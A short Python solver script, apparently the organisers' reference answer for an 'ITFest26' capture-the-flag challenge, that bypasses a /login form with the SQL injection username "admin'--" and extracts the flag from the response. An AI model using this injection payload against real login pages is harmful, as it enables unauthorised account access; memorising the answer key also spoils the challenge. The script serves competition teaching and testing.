#!/usr/bin/env python3
# Solver reference (untuk panitia, jangan dikasih ke peserta)
#
# Usage:
#   python3 solve.py http://127.0.0.1:5000
#   python3 solve.py http://<host>:<port>

import sys
import re
import requests

if len(sys.argv) < 2:
    print("Usage: python3 solve.py <base_url>")
    sys.exit(1)

base_url = sys.argv[1].rstrip("/")

session = requests.Session()

payload = {
    "username": "admin'--",
    "password": "anything",
}

r = session.post(f"{base_url}/login", data=payload, allow_redirects=True)

match = re.search(r"ITFest26\{[^}]*\}", r.text)
if match:
    print("Flag found:", match.group(0))
else:
    print("Exploit failed, response snippet:")
    print(r.text[:500])
